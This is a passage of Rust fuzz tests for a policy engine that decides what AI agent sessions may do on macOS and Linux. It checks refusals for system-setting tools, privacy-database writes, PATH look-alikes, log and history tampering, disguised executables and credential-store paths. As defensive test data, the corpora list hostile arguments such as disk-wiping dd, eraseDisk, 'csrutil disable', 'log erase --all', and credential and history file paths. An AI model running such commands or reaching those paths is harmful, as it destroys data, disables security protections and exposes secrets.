                for prefix in ["", "(*", "(* \"", "/*", "//", "--", "#", "<!--", "`", "`${", "'", "\"", "|", "«", "/", "\\", "\\u{", "(* -- *) *)", "var r = /\"/;", "a = {", "x ? \"", "set s to \""] {
                    for suffix in ["", "*)", "*/", "\"", "'", "`", "}", "|", "»", "\\", "-->", "\n-- *)", "\n// */"] {
                        let wrapped = format!("{prefix}\n{text}\n{suffix}");
                        assert!(asks(&[&wrapped]), "{text:?} wrapped in {prefix:?} {suffix:?}");
                        assert!(asks(&[prefix, &text, suffix]), "{text:?} between statements {prefix:?} {suffix:?}");
                    }
                }
            }
        },
    );
}

/// A settings tool's arguments are judged without a panic, and an argument
/// list refused, read whole, stays refused when more arguments follow it.
#[test]
fn a_settings_tools_arguments_are_judged_and_a_refusal_stands_when_more_follow() {
    use policy::settings::{changes, decide, Tool};
    const NAMED: [Tool; 16] = [
        Tool::Socketfilterfw,
        Tool::Pfctl,
        Tool::Spctl,
        Tool::Csrutil,
        Tool::Nvram,
        Tool::Diskutil,
        Tool::Dd,
        Tool::Asr,
        Tool::Newfs,
        Tool::Log,
        Tool::Fdisk,
        Tool::Gpt,
        Tool::Pdisk,
        Tool::Fdesetup,
        Tool::Networksetup,
        Tool::Profiles,
    ];
    let tools: Vec<Tool> = NAMED.into_iter().chain(policy::settings::Further::all().map(Tool::Further)).collect();
    let corpus: Vec<Vec<u8>> = [
        "\x00--setglobalstate off",
        "\x00--getglobalstate --listapps",
        "\x01-e",
        "\x01-s rules -vv",
        "\x01-t x -T add 1.2.3.4",
        "\x01-n -f /etc/pf.conf",
        "\x02--global-disable",
        "\x02--assess -t execute /tmp/x",
        "\x03disable",
        "\x03status",
        "\x04boot-args=-v",
        "\x04-p",
        "\x05eraseDisk APFS x disk4",
        "\x05apfs deleteVolume disk5s1",
        "\x05list",
        "\x06if=/dev/zero of=/dev/rdisk4 bs=1m",
        "\x06if=/dev/disk4 of=/tmp/x",
        "\x07restore --source x --target y",
        "\x08-v x /dev/rdisk4s1",
        "\x10-setremotelogin on",
        "\x11-n -u me -p x",
        "\x14load -p /tmp/x.kext",
        "\x19--schedule off",
        "\x1areset All",
        "\x1f--nc stop Work",
        "\x09erase --all",
        "\x09show --last 5m",
        "\x09config --mode level:off",
        "\x09config --status",
        "\x0a-i /dev/disk4",
        "\x0bcreate disk4",
        "\x0bshow disk4",
        "\x0c-l /dev/disk4",
        "\x0cdisk4",
        "\x0denable",
        "\x0dstatus",
        "\x0e-setdnsservers Wi-Fi 1.2.3.4",
        "\x0e-getdnsservers Wi-Fi",
        "\x0fremove -all",
        "\x0flist",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let tag = model::AgentTag {
        kind: model::AgentKind::ClaudeCode,
        session: "800.2".into(),
        root_token: model::ProcessToken::for_test(800, 2),
        outer: None,
    };
    fuzz::run(
        Target::new("policy-settings-args", corpus).dict(&[b"--set", b"-d", b"erase", b"of=/dev/disk", b"restore", b"=", b" -- ", b"\n", b"--mode", b"developer-mode", b"-setdns"]),
        move |bytes| {
            let Some((first, rest)) = bytes.split_first() else { return };
            let tool = tools[usize::from(*first) % tools.len()];
            let (head, tail) = rest.split_at(rest.len() / 2);
            let (head, tail) = (String::from_utf8_lossy(head).into_owned(), String::from_utf8_lossy(tail).into_owned());
            let words = |s: &str| -> Vec<String> { std::iter::once("x".to_owned()).chain(s.split_whitespace().map(str::to_owned)).collect() };
            let a = words(&head);
            let seen = changes(tool, &a, true, None);
            let d = decide(tool, &a, true, None, Some(&tag));
            assert_eq!(d.would == model::Verdict::Deny, seen.is_some(), "{tool:?} {a:?}");
            assert_eq!(decide(tool, &a, true, None, None), policy::Decision::ALLOW, "the developer's own: {tool:?} {a:?}");
            assert!(changes(tool, &a, false, None).is_some(), "not read whole: {tool:?} {a:?}");
            // tccutil is told an app's name after the service, and resets that
            // app's choices alone.
            if seen.is_some() && !matches!(tool, Tool::Further(f) if f.name() == "tccutil") {
                // pdisk is told a device's read command after its name, so
                // a word that starts like one is left out of what is appended.
                let words: Vec<String> = tail.split_whitespace().filter(|w| tool != Tool::Pdisk || !w.starts_with('-')).map(str::to_owned).collect();
                let mut more = a.clone();
                more.extend(words);
                assert!(changes(tool, &more, true, None).is_some(), "{tool:?} {a:?} then {tail:?}");
                more.push(String::new());
                assert!(changes(tool, &more, true, None).is_some(), "{tool:?} {a:?} then an empty argument");
                for word in ["status", "list", "show", "info", "--getglobalstate", "--assess", "-p", "-sr", "-n", "if=/dev/disk0"] {
                    if tool == Tool::Pdisk && word.starts_with('-') {
                        continue;
                    }
                    let mut longer = a.clone();
                    longer.push(word.to_owned());
                    assert!(changes(tool, &longer, true, None).is_some(), "{tool:?} {a:?} then {word:?}");
                }
            }
        },
    );
}

/// A set-ID bit is judged by the mode, Apple's mark and the identifier alone
/// and never outside a session.
#[test]
fn a_set_id_bit_is_judged_only_in_a_session() {
    use model::{AgentKind, AgentTag, ProcessToken};
    let session = AgentTag { kind: AgentKind::Codex, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let corpus = vec![vec![0, 0, 0x08, 0xed, 1], vec![0, 0, 0x09, 0xed, 0, b'x'], vec![0xff, 0xff, 0xff, 0xff, 1, b'c', b'o', b'm']];
    fuzz::run(Target::new("policy-set-id", corpus), move |bytes| {
        let (head, id) = bytes.split_at(bytes.len().min(5));
        let mode = head.iter().take(4).fold(0u32, |m, b| (m << 8) | u32::from(*b));
        let platform = head.get(4).is_some_and(|b| b & 1 == 1);
        let id = String::from_utf8_lossy(id.get(..id.len().min(300)).unwrap_or_default()).into_owned();
        for signing in [None, Some(id.as_str())] {
            assert_eq!(policy::elevate::decide_set_id(mode, platform, signing, None), policy::Decision::ALLOW);
            let d = policy::elevate::decide_set_id(mode, platform, signing, Some(&session));
            let bits = mode & (policy::elevate::SET_USER_ID | policy::elevate::SET_GROUP_ID) != 0;
            if !bits || (platform && signing.is_some_and(|s| !s.is_empty() && policy::elevate::tool("", Some(s), true).is_none())) {
                assert_eq!(d, policy::Decision::ALLOW, "{mode:o} {platform} {signing:?}");
            } else {
                assert_eq!(d.would, model::Verdict::Deny, "{mode:o} {platform} {signing:?}");
            }
        }
    });
}

/// A path as a session gives it for a change, however mutated: never judged
/// outside a session or for a read, refused for a session only when it is one
/// of the privacy database's places or too long to be read, and a database is
/// never also the folder that holds one.
#[test]
fn a_path_is_judged_against_the_privacy_database_only_as_its_places_say() {
    use model::{AgentKind, AgentTag, ProcessToken};
    use policy::privacy::{self, Act};
    let session = AgentTag { kind: AgentKind::BuildScript, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [
        "/Library/Application Support/com.apple.TCC/TCC.db",
        "/Users/e2/Library/Application Support/com.apple.TCC/TCC.db-wal",
        "/Users/e2/Library/Application Support/com.apple.TCC",
        "/Users/e2/Library/Application Support",
        "/Users/e2/Library/Application Support/com.apple.TCC.bak/TCC.db",
        "/private/var/root/Library/Application Support/com.apple.TCC/TCC.db-shm",
        "/System/Volumes/Data/Library/Application Support/com.apple.TCC/../com.apple.TCC/TCC.db",
        "/Users/e2/work/TCC.db",
    ]
    .iter()
    .map(|p| p.as_bytes().to_vec())
    .collect();
    fuzz::run(Target::new("policy-privacy-path", corpus).dict(&[b"/..", b"/./", b"//", b"TCC.db", b"com.apple.TCC", b"/Library", b"Application Support", b"-wal", b"/Users/e2"]), move |bytes| {
        let path = String::from_utf8_lossy(bytes).into_owned();
        for folder in [false, true] {
            assert_eq!(privacy::decide(&path, folder, Act::Change, None), policy::Decision::ALLOW, "outside a session: {path:?}");
            assert_eq!(privacy::decide(&path, folder, Act::Read, Some(&session)), policy::Decision::ALLOW, "a read: {path:?}");
            let d = privacy::decide_write(&path, folder, Some(&session));
            let refused = d.would == model::Verdict::Deny;
            let place = privacy::is_place(&path);
            match (path.len() > privacy::MAX_PATH, privacy::is_database(&path), place) {
                (true, _, _) | (_, true, _) => assert!(refused, "{path:?} {folder}"),
                (_, _, false) => assert!(!refused, "{path:?} {folder}"),
                (_, _, true) if folder => assert!(refused, "a folder moved in a held place: {path:?}"),
                _ => {}
            }
            if refused {
                assert_eq!(d.rule, Some(privacy::RULE));
            }
        }
        assert!(!(privacy::is_database(&path) && privacy::holds_database(&path)), "{path:?}");
        assert_eq!(privacy::is_place(&path), privacy::is_database(&path) || privacy::holds_database(&path), "{path:?}");
    });
}

/// A session of `kind`, for the look-alike rule's tests.
fn session(kind: model::AgentKind) -> model::AgentTag {
    model::AgentTag { kind, session: "200.2".into(), root_token: model::ProcessToken::for_test(200, 2), outer: None }
}

/// Whether `path` ends, once resolved and folded as the volume folds a name,
/// in one of the look-alike rule's names: this test's own reading, which
/// resolves `.` and `..` as it goes and looks at nothing else.
fn resolves_to_a_name(path: &str) -> bool {
    let mut parts: Vec<String> = Vec::new();
    for c in path.split('/') {
        match c {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            c => parts.push(model::name::fold(c)),
        }
    }
    parts.last().is_some_and(|c| policy::lookalike::NAMES.contains(&c.as_str()))
}

/// A path is judged by its last component and its place alone, whatever
/// else it holds: refused exactly when a session puts it where a folder on
/// the PATH is and it ends in a name that is not self-protection's, never
/// for no one, and never past the bound, whatever the bytes.
#[test]
fn a_path_is_refused_only_for_a_session_by_its_name_and_its_place() {
    use model::{AgentKind, Verdict};
    use policy::footholds::Setting;
    use policy::{lookalike, persist, tamper, Decision, Platform};
    let corpus: Vec<Vec<u8>> = [
        "/Users/e2/.local/bin/guard",
        "/Users/e2/bin/Guard-Launch",
        "/usr/local/bin/guard-setup",
        "/usr/local/bin/guard",
        "/opt/homebrew/bin/git-credential-guard/",
        "/opt/homebrew/sbin/./x/../guard",
        "/home/dev/.nvm/versions/node/v22.11.0/bin/guard",
        "/home/dev/.local/share/fnm/node-versions/v22.11.0/installation/bin/guard",
        "/root/.local/bin/guard",
        "/Users/e2/work/guard",
        "/tmp/guard2",
        "/System/Volumes/Data/Users/e2/.cargo/bin/guard",
        "/Users/e2/.local/bin/guard/x/..",
        "guard",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    fuzz::run(Target::new("policy-lookalike-path", corpus).dict(&[b"guard", b"/bin/", b"/..", b"/./", b"\xc5\xbf", b"/.local/bin/"]), |bytes| {
        let path = String::from_utf8_lossy(bytes).into_owned();
        let kind = if bytes.len() % 2 == 0 { AgentKind::ClaudeCode } else { AgentKind::InstallScript };
        let tag = session(kind);
        for platform in [Platform::MacOs, Platform::Linux] {
            for folder in [false, true] {
                assert_eq!(lookalike::decide(platform, &path, folder, None), Decision::ALLOW, "outside every session: {path:?}");
                let d = lookalike::decide(platform, &path, folder, Some(&tag));
                let own = match platform {
                    Platform::MacOs => tamper::is_guard(&path),
                    Platform::Linux => tamper::is_guard_linux(path.as_bytes()),
                };
                let expected = path.len() <= lookalike::MAX_PATH
                    && resolves_to_a_name(&path)
                    && !own
                    && persist::planted_on(platform, &path).is_some_and(|p| p.on_path);
                if expected {
                    assert_eq!((d.would, d.rule), (Verdict::Deny, Some(lookalike::RULE)), "{path:?}");
                } else {
                    assert_eq!(d, Decision::ALLOW, "{path:?}");
                }
                let told = lookalike::decide_with(Setting::Told, platform, &path, folder, Some(&tag));
                assert_eq!((told.would, told.rule), if expected { (Verdict::Log, Some(lookalike::RULE)) } else { (Verdict::Allow, None) }, "{path:?}");
                assert_eq!(lookalike::decide_with(Setting::Off, platform, &path, folder, Some(&tag)), Decision::ALLOW, "{path:?}");
                assert_eq!(lookalike::decide_with(Setting::Refused, platform, &path, folder, Some(&tag)), d, "{path:?}");
            }
        }
    });
}

/// A hostile path costs a bound: a megabyte of one component, a million
/// components, a million `..`, each ending in a name, and the longest path
/// the rule judges, spelt with many components, with `..` and with a long
/// last one, all within 200 ms and holding next to nothing, past the bound
/// holding nothing at all.
#[test]
fn a_hostile_path_costs_a_bound_in_time_and_memory() {
    use std::time::{Duration, Instant};

    use model::AgentKind;
    use policy::{lookalike, Platform};
    let tail = "/Users/e2/.local/bin/guard";
    let near = |unit: &str| format!("{}{tail}", unit.repeat((lookalike::MAX_PATH - tail.len()) / unit.len()));
    let past: Vec<(&str, String)> = vec![
        ("a megabyte in one component", format!("/{}/guard", "a".repeat(1 << 20))),
        ("a million components", format!("{}/guard", "/a".repeat(1_000_000))),
        ("a million parents", format!("{}/guard", "/..".repeat(1_000_000))),
        ("a million dots then the place", format!("{}{tail}", "/.".repeat(1_000_000))),
        ("a megabyte of slashes", format!("{}guard", "/".repeat(1 << 20))),
        ("a megabyte of non-ASCII in the name", format!("/Users/e2/.local/bin/{}", "\u{17F}".repeat(1 << 19))),
    ];
    let within: Vec<(&str, String)> = vec![
        ("the longest path of many components", near("/a")),
        ("the longest path of parents", near("/..")),
        ("the longest path of dots", near("/.")),
        ("the longest path of slashes", near("/")),
        ("the longest path with a long last component", format!("/Users/e2/.local/bin/{}", "g".repeat(lookalike::MAX_PATH - 22))),
        ("the longest path ending in a parent", format!("{}/Users/e2/.local/bin/guard/x/..", "/a".repeat((lookalike::MAX_PATH - 33) / 2))),
        ("the longest path of a name's spellings", format!("/Users/e2/.local/bin/{}", "\u{17F}".repeat((lookalike::MAX_PATH - 22) / 2))),
    ];
    // 200 ms in a release build, as the work bound says; a build with no optimisation, on a loaded host, is given a wider one.
    let limit = if cfg!(debug_assertions) { Duration::from_secs(5) } else { Duration::from_millis(200) };
    let (mut slowest, mut most) = (Duration::ZERO, 0);
    for kind in [AgentKind::ClaudeCode, AgentKind::InstallScript] {
        let tag = session(kind);
        for (what, path) in &past {
            for platform in [Platform::MacOs, Platform::Linux] {
                for folder in [false, true] {
                    let began = Instant::now();
                    let (d, peak) = fuzz::counting::peak_during(|| lookalike::decide(platform, path, folder, Some(&tag)));
                    let took = began.elapsed();
                    assert_eq!(d, policy::Decision::ALLOW, "{what}");
                    assert!(took < limit, "{what}: {took:?}");
                    assert_eq!(peak, 0, "{what}: held {peak} bytes past the bound");
                    slowest = slowest.max(took);
                }
            }
        }
        for (what, path) in &within {
            assert!(path.len() <= lookalike::MAX_PATH, "{what}: {}", path.len());
            for platform in [Platform::MacOs, Platform::Linux] {
                for folder in [false, true] {
                    let began = Instant::now();
                    let (_, peak) = fuzz::counting::peak_during(|| lookalike::decide(platform, path, folder, Some(&tag)));
                    let took = began.elapsed();
                    assert!(took < limit, "{what}: {took:?}");
                    assert!(peak <= 64 * path.len() + (1 << 16), "{what}: held {peak} bytes");
                    (slowest, most) = (slowest.max(took), most.max(peak));
                }
            }
        }
    }
    eprintln!("lookalike hostile paths: slowest {} us, most held {most} bytes", slowest.as_micros());
}

fn traces_session() -> model::AgentTag {
    model::AgentTag { kind: model::AgentKind::ClaudeCode, session: "7.1".into(), root_token: model::ProcessToken::for_test(7, 1), outer: None }
}

/// A path is judged for R-044 whatever bytes it holds: none past a page, a
/// place only below one of its roots, a kernel's ` (deleted)` no part of it,
/// and every decision as the table says, by this test's own reading: a
/// session's open for writing refused for a place but the known hosts, its
/// removal told, and the developer's nothing.
#[test]
fn a_path_is_judged_for_the_traces_rule_only_as_its_table_says() {
    use model::Verdict;
    use policy::Platform;
    use policy::traces::{self, Kind};

    let known: Vec<(String, Kind)> = [
        ("/home/e2/.bash_history", Kind::ShellHistory),
        ("/root/.python_history", Kind::ToolHistory),
        ("/var/log/auth.log.1", Kind::SystemLog),
        ("/var/log/journal/0123456789abcdef/system.journal", Kind::SystemLog),
        ("/run/log/journal/0123456789abcdef/system.journal", Kind::SystemLog),
        ("/var/log/wtmp", Kind::Accounting),
        ("/run/utmp", Kind::Accounting),
        ("/home/e2/.ssh/known_hosts", Kind::KnownHosts),
        ("/etc/ssh/ssh_known_hosts", Kind::KnownHosts),
        ("/var/spool/mail/e2", Kind::MailSpool),
        ("/home/e2/Maildir/new/1.M2.host", Kind::MailSpool),
        ("/home/e2/.thunderbird/abc.default/ImapMail/imap.example.com/msgFilterRules.dat", Kind::MailRule),
        ("/home/e2/.procmailrc", Kind::MailRule),
        ("/home/e2/.qmail-lists", Kind::MailRule),
    ]
    .iter()
    .map(|(p, k)| ((*p).to_owned(), *k))
    .collect();
    let corpus: Vec<Vec<u8>> = known.iter().map(|(p, _)| p.as_bytes().to_vec()).collect();
    let tag = traces_session();
    let dict: [&[u8]; 12] = [b"/var/log/", b"/home/", b"/root/", b"/run/", b".bash_history", b" (deleted)", b"/..", b"//", b"known_hosts", b"auth.log", b".thunderbird", b"Maildir"];
    fuzz::run(Target::new("policy-traces-path", corpus).dict(&dict), move |bytes| {
        let shown = || fuzz::show(bytes, 200);
        assert_eq!(traces::place_on(Platform::MacOs, bytes), None, "{}", shown());
        let place = traces::place_on(Platform::Linux, bytes);
        let trimmed = bytes.strip_suffix(b" (deleted)").unwrap_or(bytes);
        if trimmed.len() > traces::MAX_PATH || !trimmed.starts_with(b"/") {
            assert_eq!(place, None, "{}", shown());
        }
        if let Some(p) = place {
            let roots: [&[u8]; 8] = [b"/var/log/", b"/run/", b"/var/run/", b"/var/mail/", b"/var/spool/mail/", b"/etc/ssh/", b"/home/", b"/root/"];
            assert!(roots.iter().any(|r| trimmed.starts_with(r)), "{}", shown());
            assert_eq!((p.writes_refused, p.removal_told), (p.kind != Kind::KnownHosts, true), "{}", shown());
        }
        if !bytes.ends_with(b" (deleted)") && bytes.len() + 10 <= traces::MAX_PATH {
            let again = [bytes, b" (deleted)"].concat();
            assert_eq!(traces::place_on(Platform::Linux, &again), place, "{}", shown());
        }
        if let Some((_, kind)) = known.iter().find(|(p, _)| p.as_bytes() == bytes) {
            assert_eq!(place.map(|p| p.kind), Some(*kind), "{}", shown());
        }
        for writes in [false, true] {
            let session = traces::decide_open_on(Platform::Linux, bytes, writes, Some(&tag));
            let refused = writes && place.is_some_and(|p| p.writes_refused);
            assert_eq!((session.would == Verdict::Deny, session.rule.is_some()), (refused, refused), "{}", shown());
            let developer = traces::decide_open_on(Platform::Linux, bytes, writes, None);
            assert_eq!((developer.would, developer.rule), (Verdict::Allow, None), "{}", shown());
        }
        let removal = traces::decide_removal_on(Platform::Linux, bytes, Some(&tag));
        assert_eq!((removal.would == Verdict::Log, removal.rule.is_some()), (place.is_some(), place.is_some()), "{}", shown());
        let developer = traces::decide_removal_on(Platform::Linux, bytes, None);
        assert_eq!((developer.would, developer.rule), (Verdict::Allow, None), "{}", shown());
    });
}

/// The hostile paths of R-044, a 1 MiB path, a million parts, a million `..`
/// and the longest path it reads built to be read as far as it can, are each
/// judged within 200 ms, as a release build runs, and with nothing held in
/// memory at any moment.
#[test]
fn hostile_paths_are_judged_for_the_traces_rule_in_a_moment_and_with_no_memory() {
    use policy::Platform;
    use policy::traces::{self, MAX_PATH};

    let long = |head: &[u8], part: &[u8]| -> Vec<u8> { [head, &part.repeat((MAX_PATH - head.len()) / part.len())].concat() };
    let paths: Vec<Vec<u8>> = vec![
        vec![b'/'; 1 << 20],
        [b"/var/log/auth.log".as_slice(), &vec![b'/'; 1 << 20]].concat(),
        b"/..".repeat(1_000_000),
        b"/a".repeat(1_000_000),
        long(b"/home/dev/.sieve", b"/a"),
        long(b"/home/dev/.thunderbird/p/Mail", b"/d"),
        [long(b"/home/dev/.thunderbird/p/Mail", b"/d").as_slice(), b"/msgFilterRules.dat"].concat(),
        long(b"/var/log/journal", b"/j"),
        b"/".repeat(MAX_PATH),
        long(b"", b"/.."),
        [vec![b'x'; MAX_PATH], b" (deleted)".to_vec()].concat(),
    ];
    let tag = traces_session();
    let limit = if cfg!(debug_assertions) { std::time::Duration::from_secs(2) } else { std::time::Duration::from_millis(200) };
    let mut slowest = std::time::Duration::ZERO;
    for p in &paths {
        let began = std::time::Instant::now();
        let (_, held) = fuzz::counting::peak_during(|| {
            std::hint::black_box(traces::place_on(Platform::Linux, p));
            std::hint::black_box(traces::decide_open_on(Platform::Linux, p, true, Some(&tag)));
            std::hint::black_box(traces::decide_removal_on(Platform::Linux, p, Some(&tag)));
        });
        slowest = slowest.max(began.elapsed());
        assert!(began.elapsed() < limit, "{:?} for a path of {} bytes", began.elapsed(), p.len());
        assert_eq!(held, 0, "a path of {} bytes held memory", p.len());
    }
    eprintln!("R-044: {} hostile paths, the slowest judged in {slowest:?}, none holding memory", paths.len());
}

/// The final name of `path` and whether it holds a bidirectional control, by
/// this test's own reading of the Unicode character database's list.
fn bidi_in_name(path: &[u8]) -> (usize, bool) {
    let name = path.rsplit(|b| *b == b'/').next().unwrap_or_default();
    let bidi = std::str::from_utf8(name).is_ok_and(|s| s.chars().any(|c| matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')));
    (name.len(), bidi)
}

/// A path and the start of a file, as a session's creation or run names
/// them, are judged only as the tables say, whatever their bytes: a path past
/// its bound or a name past its own is never told, a bidirectional control in
/// a name always is, an identifier is a slice of the head within its bounds,
/// and a process outside every session is never judged.
#[test]
fn a_path_and_a_head_are_judged_only_as_the_tables_say_within_their_bounds() {
    use policy::disguise::{self, BuildIds, Tell};
    let mut elf = vec![0u8; 0x200];
    elf[..6].copy_from_slice(&[0x7f, b'E', b'L', b'F', 2, 1]);
    elf[0x20..0x28].copy_from_slice(&64u64.to_le_bytes());
    elf[0x36..0x38].copy_from_slice(&56u16.to_le_bytes());
    elf[0x38..0x3a].copy_from_slice(&1u16.to_le_bytes());
    elf[64..68].copy_from_slice(&4u32.to_le_bytes());
    elf[72..80].copy_from_slice(&0x180u64.to_le_bytes());
    elf[96..104].copy_from_slice(&36u64.to_le_bytes());
    elf[0x180..0x184].copy_from_slice(&4u32.to_le_bytes());
    elf[0x184..0x188].copy_from_slice(&20u32.to_le_bytes());
    elf[0x188..0x18c].copy_from_slice(&3u32.to_le_bytes());
    elf[0x18c..0x190].copy_from_slice(b"GNU\0");
    let nul = |path: &[u8], head: &[u8]| [path, &[0u8][..], head].concat();
    let corpus = vec![
        nul(b"/home/dev/invoice\xe2\x80\xaegpj.sh", &[]),
        nul(b"/tmp/.hidden/sshd", &[]),
        nul(b"/dev/shm/x", b"\x7fELF"),
        nul(b"/home/dev/update", &elf),
        nul(b"/home/dev/report.PDF", b"\x7fELF....UPX!"),
        nul(b"/home/dev/name ", &[]),
        nul(b"/home/dev/rep\xe2\x80\x8bort", &[]),
        nul(b"/tmp/.X11-unix/X0", &[]),
        nul(b"/home/dev/ab\xffcd", &[]),
        nul(b"/private/tmp/NSCreateObjectFileImageFromMemory-Xk3f9Zq1", b"\xcf\xfa\xed\xfe....UPX!"),
        nul(b"/Users/dev/x", b"\xca\xfe\xba\xbe\0\0\0\x02\x01\0\0\x0c\0\0\0\0\0\0\x40\0\0\0\x40\0\0\0\0\x0e"),
    ];
    let ids = BuildIds::from_heads(&[(vec!["curl".to_owned()], elf.clone())]);
    assert_eq!(ids.len(), 1);
    fuzz::run(Target::new("disguise-path", corpus).dict(&[b"\xe2\x80\xae", b"\xe2\x80\x8b", b"/tmp/", b"/dev/shm/", b"/.", b"UPX!", b"\x7fELF", b"GNU\0", b"//"]), move |bytes| {
        let (path, head) = match bytes.iter().position(|b| *b == 0) {
            Some(i) => (&bytes[..i], &bytes[i + 1..]),
            None => (bytes, &[][..]),
        };
        let (name_len, bidi) = bidi_in_name(path);
        let (name, exec, with_ids) = (disguise::name_tell(path), disguise::exec_tell(path, head, &BuildIds::EMPTY), disguise::exec_tell(path, head, &ids));
        if path.len() > disguise::MAX_PATH || name_len > disguise::MAX_NAME || name_len == 0 {
            assert_eq!((name, exec, with_ids), (None, None, None), "{}", fuzz::show(path, 64));
        } else if bidi {
            assert_eq!((name, exec, with_ids), (Some(Tell::BidiControl), Some(Tell::BidiControl), Some(Tell::BidiControl)));
        }
        if let Some(t @ (Tell::BidiControl | Tell::InvisibleCharacter | Tell::TrailingSpace)) = name {
            assert_eq!(exec, Some(t));
        }
        if exec == Some(Tell::Packed) {
            assert!(head.starts_with(b"\x7fELF") && head.windows(4).take(disguise::MAX_HEAD).any(|w| w == b"UPX!"));
        }
        // macOS's own reading of the same bytes.
        let made = disguise::mac::name_tell(path);
        assert!(made.is_none_or(|(_, at)| path.starts_with(at)), "{}", fuzz::show(path, 64));
        assert!(!bidi || made.is_some() || path.len() > disguise::MAX_PATH || name_len > disguise::MAX_NAME);
        assert!(disguise::mac::programs(head).len() <= disguise::mac::MAX_PROGRAMS);
        if disguise::mac::packed(head) {
            assert!(head.starts_with(b"\xcf\xfa\xed\xfe") && head.windows(4).take(disguise::MAX_HEAD).any(|w| w == b"UPX!"));
        }
        if let Some(id) = disguise::build_id(head) {
            let (start, end) = (id.as_ptr() as usize - head.as_ptr() as usize, id.as_ptr() as usize - head.as_ptr() as usize + id.len());
            assert!((disguise::MIN_ID..=disguise::MAX_ID).contains(&id.len()) && end <= head.len().min(disguise::MAX_HEAD) && start >= 0x20);
        }
        let t = model::AgentTag { kind: model::AgentKind::ClaudeCode, session: "7.1".into(), root_token: model::ProcessToken::for_test(7, 1), outer: None };
        for d in [disguise::decide_exec_on(Some(&t), path, head, &ids), disguise::decide_name_on(Some(&t), path)] {
            assert!(d.would != model::Verdict::Deny && (d.rule == Some(disguise::RULE)) == (d.would == model::Verdict::Log));
            assert_eq!(disguise::tell_of(&d).is_some(), d.rule.is_some());
        }
        assert_eq!(disguise::decide_exec_on(None, path, head, &ids), policy::Decision::ALLOW);
        assert_eq!(disguise::decide_name_on(None, path), policy::Decision::ALLOW);
    });
}

/// The Linux home's places (browsers, keys, tool logins, NSS keys, mail) and
/// R-100's tell of a history write, judged over any bytes taken as a path:
/// none panics, a tell is never a refusal and never a credential, the
/// developer's is no decision, and none of the new places means anything on
/// macOS.
#[test]
fn linux_records_are_judged_whole_whatever_the_bytes() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::{Credential, Decision, Platform, credential_folder_on, holds_protected_on, protected_on, records};
    let corpus: Vec<Vec<u8>> = [
        "/home/dev/.bash_history",
        "/home/dev/.local/share/fish/fish_history",
        "/home/dev/.config/google-chrome/Default/Network/Cookies",
        "/home/dev/snap/firefox/common/.mozilla/firefox/abc/key4.db",
        "/home/dev/.var/app/org.chromium.Chromium/config/chromium/Default/Login Data",
        "/home/dev/.gnupg/private-keys-v1.d/0123.key",
        "/home/dev/.password-store/email/work.gpg",
        "/home/dev/.config/doctl/config.yaml",
        "/home/dev/.pki/nssdb/key4.db",
        "/home/dev/Maildir/cur/1700000000.M1P1.host:2,S",
        "/home/dev/.thunderbird/abc.default/ImapMail/imap.example.org/INBOX",
        "/root/.msmtprc",
        "/Users/e2/.config/doctl/config.yaml",
        ".bash_history",
        "Maildir/new/x",
        "Library/Mail/V10/MailData/Envelope Index",
        "Library/Messages/chat.db",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let dict: &[&[u8]] = &[b"/home/", b"/root/", b"/Users/", b"Library/Messages/", b"Library/Mail/", b"/./", b"/../", b"//", b"Maildir", b"mail", b".thunderbird", b".mozilla", b"snap", b".var", b"app", b"config", b"private-keys-v1.d", b".password-store", b".bash_history", b"history", b" (deleted)", b"\xff"];
    fuzz::run(Target::new("linux-records", corpus).dict(dict), |bytes| {
        // Each function reads the path in one pass, and this judges ten of
        // them for each case: an input past 32 KiB is the hostile test's.
        let text = String::from_utf8_lossy(&bytes[..bytes.len().min(32 << 10)]);
        let tag = AgentTag { kind: AgentKind::ClaudeCode, session: "1.1".into(), root_token: ProcessToken::for_test(1, 1), outer: None };
        for path in [text.to_string(), format!("/home/dev/{text}"), format!("/root/.config/{text}")] {
            let (protected, holds, folder) = (protected_on(Platform::Linux, &path), holds_protected_on(Platform::Linux, &path), credential_folder_on(Platform::Linux, &path));
            let block = records::block_protected(Platform::Linux, &path);
            for writes in [true, false] {
                let told = records::decide_history_write(Platform::Linux, &path, writes, Some(&tag));
                assert_ne!(told.would, Verdict::Deny, "{path:?}: a tell is never a refusal");
                assert_eq!(told.rule.is_some(), told.would == Verdict::Log, "{path:?}");
                if told.rule.is_some() {
                    assert!(writes && protected.is_none() && block.is_some_and(|p| p.rule == records::RULE), "{path:?}: a told write of a file that is no credential, named as R-100's");
                }
                assert_eq!(records::decide_history_write(Platform::Linux, &path, writes, None), Decision::ALLOW, "{path:?}: outside every session nothing is told or recorded");
            }
            assert_eq!(protected == Some(records::MAIL), block == Some(records::MAIL), "{path:?}: a block names a mail store as the table does");
            if protected.is_some_and(|p| p.credential == Credential::MailStore) {
                assert_eq!(protected, Some(records::MAIL), "{path:?}");
            }
            // A folder a walk enters is no file that is refused as a credential by that name alone.
            let _ = (holds, folder);
            // The same names on macOS, in a home of /Users: no login of a
            // Linux tool, and mail only where Linux has it too or in macOS's own places.
            let mac = format!("/Users/e2/{}", path.rsplit_once("/home/dev/").map_or(path.as_str(), |(_, rest)| rest).trim_start_matches('/'));
            let new = |p: Option<policy::Protected>| p.is_some_and(|p| p.credential == Credential::ToolLogin || p == policy::logins::NSS_KEYS);
            assert!(!new(protected_on(Platform::MacOs, &mac)) && !new(holds_protected_on(Platform::MacOs, &mac)) && !new(credential_folder_on(Platform::MacOs, &mac)), "{mac:?}: a place of Linux's on macOS");
            if let Some(p) = protected_on(Platform::MacOs, &mac).filter(|p| p.credential == Credential::MailStore) {
                let mut at: Vec<String> = Vec::new();
                for part in mac.to_lowercase().split('/').filter(|part| !part.is_empty() && *part != ".") {
                    match part {
                        ".." => drop(at.pop()),
                        part => at.push(part.to_owned()),
                    }
                }
                let below = at[2..].join("/");
                let places = [
                    "library/mail", "library/messages", "library/thunderbird/profiles/", "library/containers/com.apple.mail/data/library/mail downloads",
